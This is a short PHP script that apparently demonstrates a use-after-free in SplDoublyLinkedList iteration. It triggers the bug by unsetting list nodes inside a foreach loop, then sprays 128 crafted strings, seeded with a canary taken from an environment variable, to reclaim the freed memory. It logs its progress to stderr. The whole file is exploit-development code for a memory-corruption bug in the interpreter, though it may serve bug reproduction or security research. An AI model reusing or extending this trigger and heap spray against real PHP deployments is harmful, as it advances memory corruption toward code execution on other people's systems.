<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : '';
$canary_len = strlen($canary);

fwrite(STDERR, "[*] 20856 SplDoublyLinkedList iterator UAF reclaim\n");
fwrite(STDERR, "[*] RECLAIM_CANARY hex: $canary_hex (decoded len: $canary_len)\n");

$spray = [];

$dll = new SplDoublyLinkedList();
$dll->push('a');
$dll->push('b');
$dll->push('c');

$base = str_repeat("\x00", 7);
if ($canary_len > 0) {
    for ($j = 0; $j < 3 && $j < $canary_len && (4 + $j) < 7; $j++) {
        $base[4 + $j] = $canary[$j];
    }
}

foreach ($dll as $idx => $val) {
    if ($idx == 0) {
        $dll->offsetUnset(0);
        $dll->offsetUnset(0);

        for ($i = 0; $i < 128; $i++) {
            $s = $base;
            $s[0] = chr($i & 0xff);
            $spray[] = $s;
        }
    }
}

fwrite(STDERR, "[*] spray count: " . count($spray) . "\n");
